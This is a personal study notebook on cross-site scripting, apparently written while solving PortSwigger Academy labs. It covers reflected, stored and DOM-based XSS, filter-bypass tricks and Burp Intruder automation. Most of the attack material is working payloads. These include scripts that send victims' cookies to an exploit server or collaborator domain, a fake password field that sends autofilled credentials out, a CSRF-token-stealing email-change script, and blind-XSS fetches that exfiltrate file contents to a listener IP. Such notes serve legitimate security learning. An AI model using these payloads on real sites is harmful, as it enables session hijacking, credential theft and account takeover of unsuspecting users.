__Cross-Site Scripting__ allows you to run JavaScript codes, so it returns malicious JavaScript to users, or to the site. With that, you can fully compromise their interaction with the application  ![[cross-site-scripting.svg]]


# XSS Types

- **Reflected XSS:** malicious script comes from the _HTTP request_
- **Stored XSS:** malicious script comes from the _website's database_
- **DOM-based XSS:** rather _client-side code_ than server-side code
- **Self-XSS:** only works , if the _victim submits the payload_ themselves




Here is a link for a cheat sheet: 
https://portswigger.net/web-security/cross-site-scripting/cheat-sheet


## Reflected XSS and Exploiting


### What is It?

It is basically the easiest, because  it is **reflected** to you in some way. For example, it can be in a request header, which can be unlikely to be found, but good for illustration: 

`https://insecure-website.com/status?message=All+is+well. <p>Status: All is well.</p>`

The script goes as the message!

Sometimes, if you can see how it's processed in the code, and look for the line that stores it, you can see the symbol it's being interpreted with. You probably want to try to use that character, so the payload thinks it's the end of that code, and you can write there your own!


### How to Find Them

1. **ALWAYS** test separately  for every entry point, and check if it's somehow reflected in the code. This includes parameters or inputs within the **URL query**, **message body**, **URL file paths**, **HTTP headers** and basically any user-controllable input. The main key here, is to observe where your input is being processed, and how!
	![[Pasted image 20250227100705.png]]



2. Submit random **alphanumeric values**, and observe how the site processes and gives them back (if those are even sanitized). A random alphanumeric value of around 8 characters is normally ideal. You can use Burp Intruder's [number payloads](https://portswigger.net/burp/documentation/desktop/tools/intruder/payloads/types#numbers) with randomly generated hex values to generate suitable random values. And you can use Burp Intruder's [grep payloads settings](https://portswigger.net/burp/documentation/desktop/tools/intruder/configure-attack/settings#grep-payloads) to automatically flag responses that contain the submitted value.


3. Determine the context of the processed data. Where is it stored (inside a HTML tag? in JavaScript?), how is it processed, is it sanitized or just using some kind of blacklist.


4. After you found out if something can be exploitable, only after, start automatized processes in burp, try payloads, and also do this manually. The most accurate way can be, to leave the original random value, and place the payload before or after it. It can allow you to search for it effectively, and see exactly what could went wrong




You can try to break out with the `'` escape symbol, and set your code. Let's say you try to implement the PoC `' <h2>m4t3y<h2>`
If the sanitization isn't correct, you'll get something like:
![[Pasted image 20250227100854.png]]

#### In URLs

As the name "reflected" says, it is possible to make use of user inputs, that are reflected somehow in the code


It can sometimes be a must, to check if the URL reflects your input somehow, into the code.


here is a link: `https://example.com/`


The most basic way, is to try with a text you could immediately search to. For example
`https://example.com/?m4t3y`

Now inside the code, you can search for `m4t3y`, and see if it's processed in any ways


##### Cannonical links

According to the example above, we might see something like this:

![[Pasted image 20250311112625.png]]
 `<link rel="canonical" href='https://0a5f00a003a3a5e080253a9500f70092.web-security-academy.net/?m4t3y'/>`



In this case, it is good to know what cannonical tags actually are. 
Basically, they are something, that proving to the search engine, that the server's link is the **original**. 



Now let's try to brake out of the href attribute:
![[Pasted image 20250311113403.png]]

We can see, that the code is implemented. However, to make that as a working tag, you must add another `'` behind the `alert` function.

A PoC would be: `example.com/?m4t3y'onclick='alert()`
![[Pasted image 20250311113909.png]]



Now, we managed to get a working tag. However, it's not really usable, because it's directly under the `<head>` tag. It's **not appearing directly in the website**, only in the code. 

What to do in this case?




You can use **access keys**!!! (depending on the browser, but yeah)


You can use it as an attribute, in the following way:
`example.com/?m3t3y'accesskey='x'onclick='alert()`


To **trigger access keys**, you must use some of the access keys, that depends on your OS:
- On Windows: `ALT+SHIFT+X`
- On MacOS: `CTRL+ALT+X`
- On Linux: `Alt+X`

### Example PoC's

Before trying with any PoC's, you should check how the website processes it, and how could you implement your own scripts, based on the website. 
Now to do that, I'd rather recommend using the cheat sheet above!

Some examples of basic **js code** implementations, and  **HTML tags**: 

- `<h1>asd</h1>`
- `<img src=1 onerror=alert(1)>`
- `${alert(document.domain)}`
- `<img src=x onerror="fetch('http://your.sites.ip:yourport')"/>`
- `"><script>alert(document.domain)</script>`
- `</script><script>alert(1)</script>`
- `" autofocus onfocus=alert(1) x="`
- `<script>alert("namivan gecooo")</script>`
- `<svg/ onload=alert()//`
- `</script><img src=1 onerror=alert(document.domain)>`
- `'-alert(document.domain)-'` 
- `';alert(document.domain)//`
- `document.getElementById('message').innerText = Welcome, ${user.displayName}.` (a `command symbol` before the Welcome text part
- `&apos;-alert(document.domain)-&apos;`
- `<a href="#" onclick="... var input='controllable data here'; ...">`
- `onerror=alert;throw 1`


**href:** if it contains your input inside of a href header, you want to try with these:

- `javascript:alert(1)`
- `<a href="javascript:alert(document.domain)">`


### How to Exploit Them

After we found it, if it executed in the victim's browser, then we could typically fully compromise the victim, which such as:

- Perform action that the user can perform (deleting his account, uploading a comment etc.)
- view any information the user can view 
- modify information that the user can (change username e.g)
- performing malicious attacks, that will appear to the initial users


#### Getting the Cookie


- Here is a way to test, if the site reaches yours:
```js
<script>document.location='//YOUR-EXPLOIT-SERVER-ID.exploit-server.net/'+document.cookie</script>
```



- To also view other's cookie using **an XSS attack**, you can set the script as: 
```JS
<script>
fetch('https://4sxab0kba4j2lf0n6mpb6uq9k0qren2c.oastify.com/', {
method: 'POST',
mode: 'no-cors',
body:document.cookie
});
</script>
```

- The request then would be the following:
![[Pasted image 20250125215549.png]]



If you want to post their tokens without the collaborator, you can post a comment by their name, but for that, you must check what kind of credentials would you need for that, by observing the request.
![[Pasted image 20241020232632.png]]
You can see what parameters are being processed. By that, you can create your own code, so if the user visits the site, they being triggered by your JS code, and they will **automatically post a comment, containing their session ID**.

For this, it would be the following:
```JS
<script>
window.addEventListener('DOMContentLoaded', function(){}

var token = document.getElementsByName('csrf')[0].value;
var data = new FormData();

data.append('csrf', token);
data.append('postId', 2);
data.append('comment', document.cookie);
data.append('name', 'victim');
data.append('email', 'victor@victim.net');
data.append('website', 'http://helu.net');

fetch('/post/comment, {
	  method: 'POST',
	  mode: 'no-cors',
	  body: data
});
});
</script>
```

#### Capturing Passwords


Let's say the victim on an XSS vulnerable website, uses a **password manager**:

Password managers can auto-fill the data. So if you found an XSS, you can might create a **password input**, and after it's auto-filled, send the credentials to YOUR domain.  



Here a script for it:

``` HTML
<input name=username id=username> 
<input type=password name=password onchange="if(this.value.length)fetch('https://BURP-COLLABORATOR-SUBDOMAIN',{ method:'POST', 
mode: 'no-cors', 
body:username.value+':'+this.value 
});">
```

The _onechange_ waits if it gets any input
So _if_ it seen something, that has a **length**, it sends it to our domain, separating it with a _:_ 

You can then see the results inside the request:
![[Pasted image 20250221143045.png]]

#### Bypass CSRF using XSS

Let's say a website allows you to change your information, without requesting a password. Yes, you could potentially steal their token, and make interactions from they profile!


----- CSRF tokens are **INEFFECTIVE** against XSS, because it let's users to get tokens!


Here is a script that uses this "token stealing" to change email: 
```javascript
<script> 
var req = new XMLHttpRequest(); 
req.onload = handleResponse; 
req.open('get','/my-account',true); 
req.send(); 
function handleResponse() { 
	var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
	var changeReq = new XMLHttpRequest(); 
	changeReq.open('post', '/my-account/change-email', true); 
	changeReq.send('csrf='+token+'&email=test@test.com') 
}; 
</script>
```


By publishing this script, the first user who visits the site, will change their email address to the one given. _(Only the first, because emails can be applied only to one account)_




Let's say a website has some implementations against XSS. 


_Visit "Bypass Techniques" -> "Automatization" below_



### In JavaScript

Not like triggering a pop-up window wouldn't be an execution of a JavaScript event, but here comes the nasty stuff

#### Closing the Script

An easier example is the following
Here is the script in the HTML:

```
<script> 
... 
var input = 'controllable data here'; 
... 
</script>
```


But if you'd try to escape with the `'` char, **you'll get filtered**!



In this case, to terminate the current script, here is a simple PoC:

`</script><script>print()</script>`

#### Braking Out of the String

First, observe what happens, if you try to brake out of the query

![[Pasted image 20250313135148.png]]
We can see that my escape-string has succeed, therefore I can modify the code as well

Notice that JavaScript runs only if the **syntax is right**, and that there is still a "random" `'` inside of the code
![[Pasted image 20250313140903.png]]



To make it work, add the alert event, close the tags, and set a **variable**!
(you can do it with **let**)

`m4t3y'; alert(); let szoveg = 'teszt`

which after the default query was closed with (`'`)  that was added by the code, resulted the following:
![[Pasted image 20250313140602.png]]


#### Template Literals

You can also setup you'r XSS payload, using template literals.

These are string literals, that allows embedded JavaScript expressions.
**The syntax** goes as the following: `${...}`



It can be a useful alternative, if most of characters are manually blacklisted, encoded, escaped etc.


In this example, I typed `m4t3y'` in, which shown that these are encoded in the code
![[Pasted image 20250317214230.png]]

Now, you can try with every characters you can, but all of them will be managed. Except, using a template literal!


The payload is simple:

`m4t3y${alert(1)}`
![[Pasted image 20250317214408.png]]

Which successfully caused an error!


## Stored XSS

Stored (or **persistent**/**second-order**) XSS at first, looks blind, but it can also be findable, it also gets back to the source code. 
The main difference is that Stored XSS allows you attacks, that are self-contained within the application, itself! 

It basically means we don't have to get such tings as _csrf tokens_, we implement the code to the website, and users will do their things from the site's source! It means we can get details **from logged-in users**, but with a reflected attack, you have to wait for each log-in


### How to Find Them

Unlike Reflected XSS, it **can not** be visible directly! Depends on where it is processed, and how.

Therefore, it can be time-consuming to test each and every field for that. The most accurate way can be the **burp's scanner**. But for critical, and suspicious  user-controllable inputs, you must try on-hand techniques and payloads! 


**Entry points** can be the following:

- Parameters within the query string and message body
- The URL file path
- HTTP header
- Any OOB techniques


The **first steps** of testing for stored XSS, is to locate the links between the entry and exit points!

This can be hard, because your input can come up in many places (your name in audit logs, e.g), that can be only visible to some application users. 
Meaning **manual testing isn't the most practical way**. 


A more **realistic approach**  is to work systematically through the entry points. 

### Theory
Let's say you have a vulnerable site, that allows you to write comments. It is processed in the HTML in the following way:

```HTTP
POST /post/comment HTTP/1.1 
Host: vulnerable-website.com 
Content-Length: 100 

postId=3&comment=This+post+was+extremely+helpful.&name=Carlos+Montoya&email=carlos%40normal-user.net
```

Which will be visible for other users, under the post, your comment in a following way in the site's code:
`<p>This post was extremely helpful.</p>`



Meaning if the `comment` section is not properly sanitized against stored attacks, you might be able to modify the code, as you'd do regularly. 

So an example input would be:

`comment=<script>alert(1)</script>`
(but in an encoded format, ofcourse)


Which would be implemented inside `<p></p>`, and be processed as a script image

### Base Example

![[Pasted image 20250318130532.png]]

Which allows you, to inject code. Take a look at this:
![[Pasted image 20250318130911.png]]

With **0** sanitization, our script is simply implemented

If I go back to the site, the following wait's for me :D
![[Pasted image 20250318130826.png]]


### Out-of-band

You can also check for **blind XSS**, using an image source trigger mechanism:

`<img src=x onerror="fetch('http://10.11.110.227:1337')"/>`



And set up a netcat listener to that port. If the target is vulnerable, the PoC should trigger your server:
![[Pasted image 20241231040858.png]]



To get the contents of a file, you'd normally wouldn't have permission to, you could use the following PoC:

`<img src="x" onerror="fetch('http://127.0.0.1:8080/flag.txt').then(r => r.text()).then(r => fetch('http://10.10.14.117:1337/?c=' + r)).catch(e => fetch('http://10.10.14.117:1337/?c=' + e))"/>`


## DOM-based XSS



There are many notes about this topic, but somehow no lab is actually done. 
You want to finish this topic, I'm just burned out from XSS:
https://portswigger.net/web-security/dom-based




DOM, or **Document Object Model** is a browser's representation of the elements on the page. 
In case of an insecure JavaScript (which 1.  takes **attacker-controllable value**(__source__), and 2.  passes it into a dangerous function (__sink__)). we can manipulate DOM in an alternative way (DOM function is basic, it is mostly used for loading pictures correctly etc; and not for evil stuff)

**DOM-based** vulns arise when it's passes the data from a source to a sink, which then be handled in an unsafe way

### Taint-flow Explanation

Is the process between **sources** and **sinks** mentioned above.

- **sources:** a JS property which accepts data that is pontentially attacker-controlled
an example is the `location.search` property, because it reads input from the query string (easy to manipulate): 
**source** can be any input that can be controlled by you, and stored by a document
This includes the referring URL (`document.referrer` string), or the `document.cookie` for the users's cookies

- **sinks:** potentially dangerous JavaScript function (or **DOM object**). `eval()` function is a sink e.g; because it passes the argument to the server as JavaSript. 
a HTML sink example can be the `document.body.innerHTML`: can allow injection

### Exploit (mindmap)

a usual JS element can be the`document` or  `location`. an example for it is:
```JS
goto = location.hash.slice(1) 
if (goto.startsWith('https:')) {   
	location = goto; 
}
```
This is vulnerable to **DOM-based open redirection** (see more: https://portswigger.net/web-security/dom-based/open-redirection)

An example exploit could be for it:
`https://www.innocent-website.com/example#https://www.evil-user.net`

This can redirect you by setting the location value to `evil-user.net`. It is pretty common in phishing attacks

common sources worth to look after:
``` common-sources
document.URL 
document.documentURI 
document.URLUnencoded 
document.baseURI 
location
document.cookie
document.referrer
window.name
history.pushState
history.replaceState
localStorage
sessionStorage
IndexedDB(mozIndexedDB, webkitIndexedDB, msIndexedDB) 
Database
```


### How to test for them

The Burp's scanner can find the majority of DOM XSS vulnerabilities. But here is some guide:


**Note**: most browsers will encode such params: `location.search` or `location.hash`. If your data gets URL-encoded before being processed, then the XSS probably won't work



- Testing HTML sinks
place a random number to the source's sink (`eval()`, `innerHTML` or `location.source`), then view the source, and find where your string appears (CTRL+F in **chrome's developer tools**)
For each location where your string appears within the DOM, you need to identify the context.

- Testing JS execution sinks
It's a bit harder, because your input won't necessarily appear within the DOM, so you can't search for it. Instead, you will need a **JavaScript debgger** to determine how your input is sent to a sink

You first need to find where the source is being referenced. Inside the developer tools, you can search using the `CTRL+SHIFT+F`!
![[Pasted image 20241021195007.png]]


Once you've found it, you can use the JS debugger to break a point, and follow where the value is leading us: where it is being used.
Then, as with HTML sinks, you need to refine your input to see if you can deliver a successful XSS attack.

### Testing for DOM XSS using Invader

Identifying and exploiting DOM XSS in the wild can be a tedious process, often requiring you to manually trawl through complex, minified JavaScript. 
If you use Burp's browser, however, you can take advantage of its built-in DOM Invader extension, which does a lot of the hard work for you:
https://portswigger.net/burp/documentation/desktop/tools/dom-invader

### Simple Exploits

#### Basics

Burp gave me:
![[Pasted image 20241021200321.png]]

And also left a description for it:
![[Pasted image 20241021200344.png]]
_Geez I love burp_


However, in many cases, burp won't be able to hold your hand, so let's see how we should look after it!




**First**, you should look trough the source code, and look after the item you searched. Then, you should check if there are any javascript function refering to `document`, or directly to your term!

As we right click on the search word, and try to inspect it, it gives back 2 founds:
![[Pasted image 20241022202637.png]]

Because the end symbols are `">`, we start our search term with that, and then run  a script
Brake out of the image by searching for: `"><script>alert()</script>`


#### From URL to document.write inside a select element

![[Pasted image 20241022205405.png]]
The key here will be how the `storeID` is getting processed. that would be inside of the **document.write**, so we have to customize our request for that. what requests the document.wire is the location.**search**! that window.location.search param. which means we have to work with a URL, and specify the request. 
(The `storeId` can also be found as observing with burp, in case you wouldn't be sure about the syntax)
![[Pasted image 20241024002541.png]]


To place a code inside of the document.write, we can see the URL containing only the productId. But it means, we could also set the storeId

##### CSP 
note that if you send the request from burp, it will not processed, because of how the function above handles the request. And because of we're using the URL for the attack, we should encode first the spaces between the words, with **URL-encoding**, and we should also try to avoid the symbol `'` or `"`, because they will be encoded. And if it happens, the code syntax will simply run to an error. 
-

To avoid this, let's try with a JS script that doesn't contain any of strange fields
`<img src= onerror=1 alert(document.domain)>`

Now try to url encode it, and consider, how we should end the default line
![[Pasted image 20241024003326.png]]
It means that the script should start with closing the select option, using **`"></select>`** 

The main code should look somehow like `"></select><img%20src=1%20onerror=alert(document.domain)>`

#### DOM XSS in Third Party Dependencies

Modern web applications are typically rely on **third party libraries**! Some implementations are vulnerable fro DOM XSS

E.g if you see a dollar sign `$()`, it might be a  a potential jQuery sink. 

![[Pasted image 20241024215423.png]]

a basic jQuery command can start in a HTML e.g with `javascirpt:`. Then a simple alert function. It simply works, if we put it into the URL (`window.location.search`) 
![[Pasted image 20241024222452.png]]


#### jQery Hashchange Event (real brainfuck)

jQuery used to be extremely popular, and a classic vulnerability was by a selector with the `location.hash` source. It can be used for animations or auto scrolling e.g 
This behavior was often implemented using the `hashchange` event handler. See:
```jQuery
$(window).on('hashchange', function() {
	var element = $(location.hash);
	element[0].scrollIntoView();
});
```

Recent versions patched this kind of attack, by preventing users from injecting the `#` character into the HTML. However, this still can be vulnerable in the wild, and you might be also able to avoid



To **exploit** this vulnerability, you need to trigger the `hashchange` event without user interaction. 
The simplest way for this is to deliver the exploit via **an iframe**!

`<iframe src="https://vulnerable-website.com#" onload="this.src+='<img src=1 onerror=alert(1)>'">`

The `src` attribute points to the page with an empy value: 
When `iframe` is loaded, an **XSS vector** appended to the hash, causing the `hashchange` event to fire.

In practice, it can look like the following: 
![[Pasted image 20241025022515.png]]
![[Pasted image 20241025022605.png]]

It basically means we are able to trigger the hash using the `#` symbol, and as you can see, it gives back the input: this is vulnerable to DOM XSS! You can check if it's implemented on the console:
![[Pasted image 20241025023258.png]]
It refers to a **h2** element, so if you search for one, and type it after the `#`, the site will scroll you there!

(Burp btw found it, and it gave the following PoC)
![[Pasted image 20241025023339.png]]


This creates a DOM element with a source attribute, but doesn't load into the `hash`, so we have to set it using an `iframe` for example: so the javascript changes it's value to the hash, and it will expose XSS to every user at a server-level!

`<iframe src="vulnerable.site"/#" onload="this.src+='<img src=0 onerror=print()>'"></iframe>`



The following are some of the main sinks that can lead to DOM-XSS vulnerabilities:

`document.write() document.writeln() document.domain element.innerHTML element.outerHTML element.insertAdjacentHTML element.onevent`

The following jQuery functions are also sinks that can lead to DOM-XSS vulnerabilities:

`add() after() append() animate() insertAfter() insertBefore() before() html() prepend() replaceAll() replaceWith() wrap() wrapInner() wrapAll() has() constructor() init() index() jQuery.parseHTML() $.parseHTML()`


### Prevention Against DOM XSS

To prevent yourself from this kind of attack, you should not allow **any untrusted source, to be dynamically written** into the HTML document!



# Bypass Techniques

You'll pretty likely to come across with different implementations, instead of input-sanitization. In this case, you can try out different techniques based on the rules, to break them!

## Base Methodology

Let's say some specific words are blacklisted. In this situation, you can try a few methods:

-Also keep in mind, to observe how your request is being processed, so you don't just blindly trying with random methods!

- Tag brute force: for first, you must try to check every tag and event to see if every tag are blocked (see `Automation` below!)
- If the `'` is escaped e.g; you should try to rather escape from the whole tag, and start a new one, by `</script><script>alert(1)</script>`
- If the `'` is escaped; you can try to use the char that it's escaped with, and try to use it yourself. `\'<script>alert(1)</script>`
- Encoding: URL or HTML encoding e.g
- Playing with the word: let's say the `<script>` word is banned. In this case, you can try to see if it only blocks it once, by `<scr<script>ipt>`, `<scscriptript>` or  `<scscscriptriptript>`
- Playing with the syntax: another example if the `<script>` tag is banned, you can try it with different cases, such as `<ScRipT>` or `<sCrIPt>`
- If a specific word is banned, you can also try to escape it with a new line inbetween the word. Try out `\r`, `\n` and `\t` inside the blacklisted word, to create a new-line. (e.g `java\nscript:print()`)
- Try different tags: there's almost no way, to block every tag from the user input without proper sanitization. Based on that, try with different tags. For this, check out the **cheat sheet** above, and use burp for automation!

## Black-Slash Escape

Some firewalls rely on the technique, that if you type a special character in, it puts a `\` char behind it, telling the to the JavaScript that it should be processed not as a special character, but as a regular text

For instance, this payload
`';alert(document.domain)//`

would cause this:
`\';alert(document.domain)//`

Meaning the `'` will be processed as a single text character



In this case, you could use the escape character yourself!!!


Trying with this:
`\';alert(document.domain)//`

Will be
`\\';alert(document.domain)//`

meaning that the second escape character will be processed as a regular character, so it won't hit our `'` character!

## Using HTML Encoding

Sometimes, the filterer runs before the decode-algorithm, meaning if some special character is blocked, you may try to encode it, and it might be processed, as a character of the code!

First, as always, check what happens, if you try to put a single quote, for instance
![[Pasted image 20250317205505.png]]

Notice that it gets black-slash escaped. 
Now, if you want to  make it work, try to encode it (but first, try with another `\` symbol, check above!)


You'll notice that, if you send the same URL encoded, the blocking algorithm skips it, and will be processed as the code's singe column!

Now, to make it work, notice that it's inside of a value `tracker.track()`, so you must do it right with the JavaScript's syntax. To do that, you can add an event by `+` or `-`

For example, a **working payload** would be:


`http://foo?&apos; + alert(1) + &apos;`

(The same goes with `-`)

## Automation

Let's say you've tried with encoding, and with different syntaxes, but they weren't processed in a way it'd work. 



### Get a Working Tag

If you get a message such as "Tag is blocked" e.g; you can try with differents tag, using burp's intruder.

1. Send the request to the intruder, and create a payload position between `<>`![[Pasted image 20250228113942.png]]
2. Open the cheat sheet above, and copy the tags:![[Pasted image 20250228114106.png]]
3. Paste it to the Payloads, and find out which ones are working!!![[Pasted image 20250228114354.png]]



### Get a Working Event

You can basically do the same. In this case, you're setting the **event** to the `body` tag (you can copy the events from the same as with tags)!

The payload would look something like:
![[Pasted image 20250228114617.png]]

There were a couple one in my case, but `onresize` can be the most efficient:
![[Pasted image 20250228114818.png]]

From now on, this is a working attack, if you call out the print function with it!
![[Pasted image 20250228120435.png]]
The only problem is, that this requires user interaction!
And XSS is always the best if it does not

### XSS Without User Interaction


Before doing anything, the most accurate starting point here, is to 

**Look up the cheat sheet**, and select the working tags and events for created PoC's!

![[Pasted image 20250304104558.png]]



---


To make use of it without the victim to automatically resize the page, you can use **Event listeners**!

You might have to observe what listeners are allowed, the same way you did with the tags and events.



However, another way is, if you set an **iframe** source to the vulnerable app, than the event listeners can be pulled to work!

In this environment, I've got an exploit server, so I'll craft the payload here:
![[Pasted image 20250228120622.png]]




#### Only Custom Tags Working


If you are able to create your own custom tag, you could do that by basically anything. In this case, `m4t3y` will be the tag
If you try to submit a simple `<script>` tag, it's blocked, but if custom ones are working, you should get something like:
![[Pasted image 20250228220309.png]]

Now, it's time to look for events. In my case, `onmouseover` is a way to test it, but not sure why exactly that

#### Another Way

From now on, it works using the following PoC:
`<m4t3y onmouseover='alert(document.domain)'>`

But this requires from the user, to drag the mouse to the place of the reflected element. (Aka requires user interaction)

A way to get around, is by using 3 **attributes**:
- an `id` element: to create an event
- a **tabindex** element, to make it referable
- `#` to refer to it

Here is an example, to create an event:

`<m4t3y onfocus='alert(document.cookie)' id='h4ck3d' tabindex="1">`

It should look like this inside the code:
![[Pasted image 20250228222320.png]]



To refer to it as well, you'll need to use the `#` inside of the URL!
In practice:
![[Pasted image 20250228222447.png]]


On the attack server, it would look like the following:
![[Pasted image 20250228222808.png]]


-- Notice that the lab was only solved when I used the default payload (but mine works as well in reality)

Anyways here is the exploit server's HTML script:

```HTML
<script> 
location = 'https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cxss+id%3Dx+onfocus%3Dalert%28document.cookie%29%20tabindex=1%3E#x'; 
</script>
```
